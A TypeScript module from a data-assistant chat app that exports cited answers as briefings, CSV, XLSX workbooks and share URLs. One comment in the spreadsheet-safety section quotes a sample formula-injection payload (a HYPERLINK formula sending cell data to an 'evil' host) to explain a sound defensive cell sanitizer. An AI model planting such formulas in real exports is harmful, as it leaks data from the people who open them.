// Export + share for chat answers. The point of the data assistant is that an
// answer is a *citable artifact* a stakeholder can forward — not an ephemeral
// bubble. These pure functions turn an answer (+ its citations) into:
//   - a briefing paragraph with inline numbered refs and a sources list
//     (the speechwriter / IDB analyst path);
//   - a sources CSV (the appendix path);
//   - a shareable URL that reopens the exact Q&A with citations resolved.
//
// Pure and dependency-free so they're trivially testable (chat-export.test.ts).

import type { ChatCitation } from "@server/chat/types";
import { stripSourceAttribution } from "./cite-claim";

export interface ExportTurn {
  role: "user" | "assistant";
  content: string;
}

const CITE_RE = /\[\[cite:([a-zA-Z0-9_\-:.]+)\]\]/g;
// A grounded ```futuros:viz {…} ``` block (inline or multi-line).
const VIZ_RE = /```futuros:viz[\s\S]*?```/g;
// The other machine fences the model appends (clarify-back, the
// "cómo mejorar" pilots closing). Exports must never leak their raw JSON.
const PILOTS_RE = /```futuros:pilots[\s\S]*?```/g;
const CLARIFY_RE = /```futuros:clarify[\s\S]*?```/g;
// Any structured ```futuros:* fence — used by stripViz / GuIA numberCitedRefs
// so machine blocks never leak into decision-pack prose.
const FENCE_RE = /```futuros:[a-z]+[\s\S]*?```/g;
// A fence the stream never closed (max_tokens cut or a Stop press mid-block).
const DANGLING_FENCE_RE = /```futuros:[a-z]+[\s\S]*$/;
// `"cite":"id"` inside a viz spec — those are real backing sources too.
const VIZ_CITE_RE = /"cite"\s*:\s*"([a-zA-Z0-9_\-:.]+)"/g;

/** Remove futuros:* fences (closed or dangling) from prose meant for humans
 *  (GuIA / numberCitedRefs), collapsing the blank lines they leave behind. */
export function stripViz(text: string): string {
  return text.replace(FENCE_RE, "").replace(DANGLING_FENCE_RE, "").replace(/\n{3,}/g, "\n\n");
}

/* ── machine-fence → forwardable text ─────────────────────────────────── */
// Tiny lenient guards (LLM output; wrong shapes are dropped, never thrown on —
// same posture as sanitizeVizSpec / parsePilots / parseClarify on screen).
const asText = (v: unknown): string | undefined => (typeof v === "string" && v.trim() ? v.trim() : undefined);
const asVal = (v: unknown): string | undefined =>
  typeof v === "string" && v.trim() ? v.trim() : typeof v === "number" && Number.isFinite(v) ? String(v) : undefined;
const asRec = (v: unknown): Record<string, unknown> | null => (typeof v === "object" && v !== null ? (v as Record<string, unknown>) : null);
const asRecArr = (v: unknown): Record<string, unknown>[] =>
  Array.isArray(v) ? v.map(asRec).filter((x): x is Record<string, unknown> => !!x) : [];
const citeTok = (id: unknown): string => (typeof id === "string" && id ? ` [[cite:${id}]]` : "");

/** JSON body of a machine fence (inline ```tag {…}``` or multi-line). */
function fenceBody(fence: string, tag: string): string {
  return fence.slice(tag.length).replace(/```\s*$/, "").trim();
}

/** Viz fence → labelled figure lines. Cite ids are RE-EMITTED as [[cite:id]]
 *  tokens so the briefing/workbook numbering pass gives viz-only sources the
 *  same numbered refs the CSV already lists — the two artifacts of one answer
 *  must agree. No figures → "" (mirrors the on-screen per-kind empty-guards). */
function vizFenceToText(json: string): string {
  let o: Record<string, unknown> | null = null;
  try { o = asRec(JSON.parse(json)); } catch { /* malformed → strip, as before */ }
  if (!o) return "";
  const lines: string[] = [];
  if (o.kind === "bar" || o.kind === "map") {
    for (const p of asRecArr(o.points)) {
      const v = asVal(p.value);
      if (v !== undefined) lines.push(`- ${asText(p.label) ?? "—"}: ${v}${citeTok(p.cite)}`);
    }
  } else if (o.kind === "stat") {
    for (const st of asRecArr(o.stats)) {
      const v = asVal(st.value);
      if (v !== undefined) lines.push(`- ${asText(st.label) ?? "—"}: ${v}${asText(st.unit) ? ` ${asText(st.unit)}` : ""}${citeTok(st.cite)}`);
    }
  } else if (o.kind === "line") {
    const series = asRecArr(o.series);
    for (const s of series.length ? series : [{ points: o.points } as Record<string, unknown>]) {
      const pts = asRecArr(s.points)
        .map((p) => (asVal(p.y) !== undefined ? `${asVal(p.x) ?? "?"}: ${asVal(p.y)}${citeTok(p.cite)}` : null))
        .filter((x): x is string => !!x);
      if (pts.length) lines.push(`- ${asText(s.label) ? `${asText(s.label)} — ` : ""}${pts.join(", ")}`);
    }
  } else if (o.kind === "matrix") {
    const cols = Array.isArray(o.cols) ? o.cols : [];
    for (const r of asRecArr(o.rows)) {
      const cells = asRecArr(r.cells)
        .map((c, k) => (asVal(c.value) !== undefined ? `${typeof cols[k] === "string" ? `${cols[k]}: ` : ""}${asVal(c.value)}${citeTok(c.cite)}` : null))
        .filter((x): x is string => !!x);
      if (cells.length) lines.push(`- ${asText(r.label) ?? "—"} — ${cells.join(", ")}`);
    }
  } else if (o.kind === "contradiction") {
    for (const claim of [asRec(o.claim_a), asRec(o.claim_b)]) {
      const txt = claim && asText(claim.text);
      if (txt) lines.push(`- ${claim && asText(claim.source) ? `${asText(claim.source)}: ` : ""}${txt}${citeTok(claim?.cite)}`);
    }
    if (asText(o.resolution)) lines.push(asText(o.resolution)!);
  }
  if (!lines.length) return "";
  const title = asText(o.title);
  const unit = asText(o.unit);
  const head = title ? (unit ? `${title} (${unit})` : title) : undefined;
  const note = asText(o.note);
  return [head, ...lines, note].filter((x): x is string => !!x).join("\n");
}

/** Pilots fence → the lead (when present) plus one line per pilot: its slug and
 *  the model's why. The pure export cannot reach the pilot index, so the slug
 *  stands in for the display name the on-screen card resolves. */
function pilotsFenceToText(json: string): string {
  let o: Record<string, unknown> | null = null;
  try { o = asRec(JSON.parse(json)); } catch { return ""; }
  if (!o) return "";
  const lines: string[] = [];
  if (asText(o.lead)) lines.push(asText(o.lead)!);
  for (const p of asRecArr(o.pilots)) {
    const slug = asText(p.slug);
    if (slug) lines.push(`- ${slug}${asText(p.why) ? ` — ${asText(p.why)}` : ""}`);
  }
  return lines.length > (asText(o.lead) ? 1 : 0) ? lines.join("\n") : "";
}

/** Clarify fence → its question text(s), options in parentheses. Accepts the
 *  canonical `{questions:[…]}` shape and the legacy `{question, options}`
 *  mirror a persisted old-server fence still carries. */
function clarifyFenceToText(json: string): string {
  let o: Record<string, unknown> | null = null;
  try { o = asRec(JSON.parse(json)); } catch { return ""; }
  if (!o) return "";
  const strOpts = (v: unknown): string[] =>
    Array.isArray(v) ? v.filter((x): x is string => typeof x === "string" && x.trim().length > 0).map((x) => x.trim()) : [];
  const fmt = (q: string | undefined, opts: string[]): string | null =>
    q ? (opts.length ? `${q} (${opts.join(" / ")})` : q) : opts.length ? `(${opts.join(" / ")})` : null;
  const out: string[] = [];
  for (const raw of asRecArr(o.questions)) {
    const line = fmt(asText(raw.question), strOpts(raw.options));
    if (line) out.push(line);
  }
  if (!out.length) {
    const line = fmt(asText(o.question), strOpts(o.options));
    if (line) out.push(line);
  }
  return out.join("\n");
}

/** Machine fences → forwardable text. `dropViz` keeps the copy/plain-text
 *  path's historical contract (chart dropped; the prose lead carries the
 *  answer) while briefing/workbook render the chart's figures. pilots/clarify
 *  ALWAYS render as human-readable text — raw JSON must never reach an
 *  artifact a stakeholder forwards. */
export function fencesToText(text: string, opts?: { dropViz?: boolean }): string {
  return text
    .replace(VIZ_RE, (f) => (opts?.dropViz ? "" : vizFenceToText(fenceBody(f, "```futuros:viz"))))
    .replace(PILOTS_RE, (f) => pilotsFenceToText(fenceBody(f, "```futuros:pilots")))
    .replace(CLARIFY_RE, (f) => clarifyFenceToText(fenceBody(f, "```futuros:clarify")))
    .replace(DANGLING_FENCE_RE, "")
    .replace(/\n{3,}/g, "\n\n");
}

/** Distinct citation ids referenced by an answer, in first-appearance order —
 *  including the cites carried by datapoints inside viz blocks. Ids are deduped
 *  case-insensitively (first-seen form wins): citation records are minted
 *  lowercase but the model sometimes upcases an ISO tail ([[cite:icr-BRA]]),
 *  and the server's grounding check accepts those as verified. */
export function citedIds(text: string): string[] {
  const seen = new Set<string>();
  const out: string[] = [];
  const add = (id: string) => {
    const key = id.toLowerCase();
    if (!seen.has(key)) {
      seen.add(key);
      out.push(id);
    }
  };
  for (const m of text.matchAll(CITE_RE)) add(m[1]);
  for (const m of text.matchAll(VIZ_CITE_RE)) add(m[1]);
  return out;
}

function citationLabel(c: ChatCitation): string {
  const yr = c.year ? `, ${c.year}` : "";
  return `${c.source}${yr}`;
}

/** Copy/plain-text: viz dropped (the prose lead carries it), pilots/clarify
 *  rendered as text, [[cite:id]] tokens removed. The redundant on-screen source
 *  parenthetical goes too (stripSourceAttribution), matching what the user saw. */
export function stripCitations(text: string): string {
  return stripSourceAttribution(fencesToText(text, { dropViz: true })).replace(CITE_RE, "").replace(/[ \t]{2,}/g, " ").replace(/ +([.,;:])/g, "$1").trim();
}

function stripWhitespaceArtifacts(s: string): string {
  return s.replace(/[ \t]{2,}/g, " ").replace(/ +([.,;:])/g, "$1").trim();
}

/** Replace [[cite:id]] tokens with numbered refs [n] — first-use order, only
 *  ids present in `citations` (unknown ids are removed from the prose). Returns
 *  the cleaned prose, the cited records in ref order, and the ids that were
 *  removed — so a caller (the GuIA decision pack) can render an appendix whose
 *  numbers match AND declare the removals instead of letting a cited claim
 *  silently become plain prose. Lookup is case-insensitive to match toBriefing. */
export function numberCitedRefs(
  text: string,
  citations: ChatCitation[],
): { prose: string; used: ChatCitation[]; dropped: string[] } {
  const byId = new Map(citations.map((c) => [c.id.toLowerCase(), c]));
  const used: ChatCitation[] = [];
  const dropped: string[] = [];
  const refOf = new Map<string, number>();
  const prose = stripViz(text).replace(CITE_RE, (_, id: string) => {
    const key = id.toLowerCase();
    const c = byId.get(key);
    if (!c) {
      if (!dropped.includes(id)) dropped.push(id);
      return "";
    }
    let n = refOf.get(key);
    if (n == null) {
      used.push(c);
      n = used.length;
      refOf.set(key, n);
    }
    return ` [${n}]`;
  });
  return { prose: stripWhitespaceArtifacts(prose), used, dropped };
}


/** A forwardable briefing: prose with inline numbered refs [1] and a numbered
 *  "Fuentes / Sources" list. Only the citations actually used are included.
 *  Citation lookup is case-insensitive (matching the server's grounding check
 *  and the on-screen chip registry). A cite token whose id resolves to NO
 *  record is never silently erased — that would launder an unverified claim
 *  into clean prose in the exact artifact a stakeholder forwards. It keeps a
 *  visible [?] marker and is listed under the `unverified` label. */
export function toBriefing(
  turns: ExportTurn[],
  citations: ChatCitation[],
  labels: { sources: string; you: string; futuros: string; unverified: string },
): string {
  const byId = new Map(citations.map((c) => [c.id.toLowerCase(), c]));
  const order: string[] = []; // lowercased ids, in ref-number order
  const unresolved: string[] = []; // raw ids with no record, first-seen form
  const indexOf = (key: string) => {
    let i = order.indexOf(key);
    if (i === -1) {
      order.push(key);
      i = order.length - 1;
    }
    return i + 1;
  };

  const blocks: string[] = [];
  for (const t of turns) {
    if (t.role === "user") {
      blocks.push(`${labels.you}: ${t.content.trim()}`);
    } else {
      const withRefs = stripSourceAttribution(fencesToText(t.content)).replace(CITE_RE, (_, id: string) => {
        const key = id.toLowerCase();
        if (byId.has(key)) return ` [${indexOf(key)}]`;
        if (!unresolved.some((u) => u.toLowerCase() === key)) unresolved.push(id);
        return " [?]";
      });
      blocks.push(`${labels.futuros}: ${stripWhitespaceArtifacts(withRefs)}`);
    }
  }

  let out = blocks.join("\n\n");
  if (order.length || unresolved.length) {
    const lines = order.map((key, i) => {
      const c = byId.get(key)!;
      const url = c.url ? ` · ${c.url}` : "";
      return `[${i + 1}] ${c.title} (${citationLabel(c)})${url}`;
    });
    if (unresolved.length) lines.push(`[?] ${labels.unverified}: ${unresolved.join(", ")}`);
    out += `\n\n${labels.sources}:\n${lines.join("\n")}`;
  }
  return out;
}

/** Plain transcript, citation tokens removed. */
export function toPlainText(turns: ExportTurn[], labels: { you: string; futuros: string }): string {
  return turns
    .map((t) => `${t.role === "user" ? labels.you : labels.futuros}: ${stripCitations(t.content)}`)
    .join("\n\n");
}



/* ── spreadsheet cell safety ──────────────────────────────────────────── */

// Exported cells are not all ours: a citation title can be the <title> of a web
// result the model retrieved, i.e. text an outsider chose. Excel, LibreOffice
// and Google Sheets treat a cell whose first character is = + - @ (or a leading
// tab/CR before one) as a FORMULA, not as text — so a title like
// `=HYPERLINK("https://evil/?x="&A1,"click")`, or a DDE payload, executes in the
// analyst's spreadsheet the moment they open the appendix we handed them. The
// export is a forwardable artifact aimed at exactly the people we least want to
// compromise (ministries, IFIs), which is what makes this worth guarding at the
// source rather than trusting the reader's macro settings.
//
// The standard mitigation is a leading apostrophe: spreadsheets read it as
// "the rest is literal text" and do not display it, so the cell still shows the
// title as written while never being evaluated.
const FORMULA_TRIGGER_RE = /^[\t\r\n]*[=+\-@]/;

/** Neutralize a spreadsheet formula trigger in an exported cell (CSV and XLSX alike). */
export function sanitizeSpreadsheetCell(v: string): string {
  return FORMULA_TRIGGER_RE.test(v) ? `'${v}` : v;
}

/* ── CSV (sources appendix) ───────────────────────────────────────────── */

function csvCell(v: string | number | undefined): string {
  // Numeric cells (the year column) are never a formula trigger, and the XLSX
  // `guard` below skips them for exactly that reason — stringifying first would
  // let a negative value pick up an apostrophe in the CSV that the workbook
  // never gets, so the two export paths would disagree on the same record.
  const s = typeof v === "number" ? String(v) : sanitizeSpreadsheetCell(v == null ? "" : String(v));
  // A lone CR quotes too: rows are joined with \r\n (RFC-4180), so an unquoted
  // CR inside a citation title splits one record into two.
  return /[",\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}

/** RFC-4180 CSV of the citation records used, for a spreadsheet appendix. */
export function citationsToCsv(citations: ChatCitation[]): string {
  const header = ["id", "source", "title", "year", "url"];
  const rows = citations.map((c) => [c.id, c.source, c.title, c.year ?? "", c.url ?? ""].map(csvCell).join(","));
  return [header.join(","), ...rows].join("\r\n");
}

/* ── XLSX workbook (forwardable cited artifact) ───────────────────────── */

export interface WorkbookSheet {
  name: string;
  /** Array-of-arrays grid → maps 1:1 to SheetJS aoa_to_sheet. */
  rows: (string | number)[][];
}
export interface WorkbookModel {
  sheets: WorkbookSheet[];
}

export interface WorkbookLabels {
  answerSheet: string;
  sourcesSheet: string;
  you: string;
  futuros: string;
  colRef: string;
  colSource: string;
  colTitle: string;
  colYear: string;
  colUrl: string;
  /** Label for a cited id that resolves to no record (kept visible, never erased). */
  unverified: string;
}

/**
 * Pure sheet model for an answer: a transcript sheet (assistant prose with
 * inline numbered refs) + a sources sheet of the citations actually used, keyed
 * by the same ref numbers. Dependency-free so it's unit-testable; the SheetJS
 * write happens separately in downloadWorkbook().
 */
export function answerToWorkbook(
  turns: ExportTurn[],
  citations: ChatCitation[],
  labels: WorkbookLabels,
): WorkbookModel {
  // Case-insensitive like the server's grounding check and the chip registry;
  // an id with NO record keeps a visible [?] marker + a flagged sources row
  // instead of being erased into clean uncited prose (see toBriefing).
  const byId = new Map(citations.map((c) => [c.id.toLowerCase(), c]));
  const order: string[] = []; // lowercased ids, in ref-number order
  const unresolved: string[] = []; // raw ids with no record, first-seen form
  const indexOf = (key: string) => {
    let i = order.indexOf(key);
    if (i === -1) {
      order.push(key);
      i = order.length - 1;
    }
    return i + 1;
  };

  const convo: (string | number)[][] = [];
  for (const t of turns) {
    if (t.role === "user") {
      convo.push([labels.you, t.content.trim()]);
    } else {
      const withRefs = stripSourceAttribution(fencesToText(t.content)).replace(CITE_RE, (_, id: string) => {
        const key = id.toLowerCase();
        if (byId.has(key)) return ` [${indexOf(key)}]`;
        if (!unresolved.some((u) => u.toLowerCase() === key)) unresolved.push(id);
        return " [?]";
      });
      convo.push([labels.futuros, stripWhitespaceArtifacts(withRefs)]);
    }
  }

  const sources: (string | number)[][] = [
    [labels.colRef, "id", labels.colSource, labels.colTitle, labels.colYear, labels.colUrl],
  ];
  order.forEach((key, i) => {
    const c = byId.get(key)!;
    sources.push([i + 1, c.id, c.source, c.title, c.year ?? "", c.url ?? ""]);
  });
  for (const id of unresolved) sources.push(["?", id, labels.unverified, "", "", ""]);

  // Same formula-injection guard the CSV path gets in csvCell: SheetJS writes a
  // leading "=" as a live formula, so every string cell is neutralized here,
  // where the grid is built, rather than at each push site.
  const guard = (rows: (string | number)[][]) =>
    rows.map((r) => r.map((cell) => (typeof cell === "string" ? sanitizeSpreadsheetCell(cell) : cell)));

  return {
    sheets: [
      { name: labels.answerSheet, rows: guard(convo.length ? convo : [[labels.futuros, ""]]) },
      { name: labels.sourcesSheet, rows: guard(sources) },
    ],
  };
}

/** Write a WorkbookModel to a downloaded .xlsx. SheetJS is loaded via dynamic
 *  import() so the ~1 MB library code-splits out of the main chat bundle and is
 *  only fetched when the user actually exports. No-op outside a DOM context. */
export async function downloadWorkbook(filename: string, model: WorkbookModel): Promise<void> {
  const XLSX = await import("xlsx");
  const wb = XLSX.utils.book_new();
  for (const sheet of model.sheets) {
    const ws = XLSX.utils.aoa_to_sheet(sheet.rows);
    // Excel sheet names are capped at 31 chars and forbid a few glyphs.
    const safe = sheet.name.replace(/[\\/?*[\]:]/g, " ").slice(0, 31) || "Sheet";
    XLSX.utils.book_append_sheet(wb, ws, safe);
  }
  const out = XLSX.write(wb, { bookType: "xlsx", type: "array" }) as ArrayBuffer;
  const blob = new Blob([out], {
    type: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
  });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

/* ── Share encoding ───────────────────────────────────────────────────── */

export interface SharePayload {
  v: 1;
  turns: ExportTurn[];
  citations: ChatCitation[];
  lang?: string;
}

const MAX_SHARE_BYTES = 24_000; // keep URLs well under common limits

function toBase64Url(bytes: Uint8Array): string {
  let bin = "";
  for (const b of bytes) bin += String.fromCharCode(b);
  return btoa(bin).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
}

function fromBase64Url(s: string): Uint8Array | null {
  try {
    const b64 = s.replace(/-/g, "+").replace(/_/g, "/");
    const bin = atob(b64);
    const out = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
    return out;
  } catch {
    return null;
  }
}

/** Encode a conversation into a URL-safe token, or null if it's too large. */
export function encodeShare(payload: SharePayload): string | null {
  const json = JSON.stringify(payload);
  const bytes = new TextEncoder().encode(json);
  if (bytes.length > MAX_SHARE_BYTES) return null;
  return toBase64Url(bytes);
}

/** Decode + validate a share token. Returns null on any malformed input.
 *  Contract with encodeShare: anything encodeShare emitted decodes with FULL
 *  fidelity. The old per-field caps (24 turns, 8 000 chars/turn) were tighter
 *  than the 24 000-byte encode ceiling, so a legitimately shared long briefing
 *  silently lost its tail — and its citations — on the recipient side. Now the
 *  decoded payload is bounded ONCE by the same byte ceiling (anything larger is
 *  hand-crafted, not shared, and is rejected outright rather than truncated),
 *  and the per-field caps below sit beyond what that ceiling can hold (a turn
 *  serializes to ≥ 29 bytes, so ≤ ~830 fit; a citation to ≥ 22, so ≤ ~1 100
 *  fit), so they can only ever trim adversarial input, never a real share. */
export function decodeShare(token: string): SharePayload | null {
  const bytes = fromBase64Url(token);
  if (!bytes || bytes.length > MAX_SHARE_BYTES) return null;
  try {
    const obj = JSON.parse(new TextDecoder().decode(bytes)) as SharePayload;
    if (!obj || obj.v !== 1 || !Array.isArray(obj.turns) || !Array.isArray(obj.citations)) return null;
    // Sanitize: only the fields we expect, bounded (see contract above).
    const turns = obj.turns
      .filter((t) => t && (t.role === "user" || t.role === "assistant") && typeof t.content === "string")
      .slice(0, 1000)
      .map((t) => ({ role: t.role, content: t.content.slice(0, MAX_SHARE_BYTES) }));
    const citations = obj.citations
      .filter((c) => c && typeof c.id === "string" && typeof c.source === "string")
      .slice(0, 1500);
    if (!turns.length) return null;
    return { v: 1, turns, citations, lang: typeof obj.lang === "string" ? obj.lang : undefined };
  } catch {
    return null;
  }
}

/** Build a shareable absolute URL for a conversation, or null if too large. */
export function buildShareUrl(payload: SharePayload, origin: string): string | null {
  const token = encodeShare(payload);
  if (!token) return null;
  return `${origin}/atlas#ask=${token}`;
}

/* ── Browser side-effect helpers (no-op in non-DOM contexts) ──────────── */

export async function copyToClipboard(text: string): Promise<boolean> {
  try {
    if (navigator?.clipboard?.writeText) {
      await navigator.clipboard.writeText(text);
      return true;
    }
  } catch {
    /* fall through */
  }
  try {
    const ta = document.createElement("textarea");
    ta.value = text;
    ta.style.position = "fixed";
    ta.style.opacity = "0";
    document.body.appendChild(ta);
    ta.select();
    const ok = document.execCommand("copy");
    document.body.removeChild(ta);
    return ok;
  } catch {
    return false;
  }
}

export function downloadFile(filename: string, content: string, mime: string): void {
  const blob = new Blob([content], { type: mime });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}
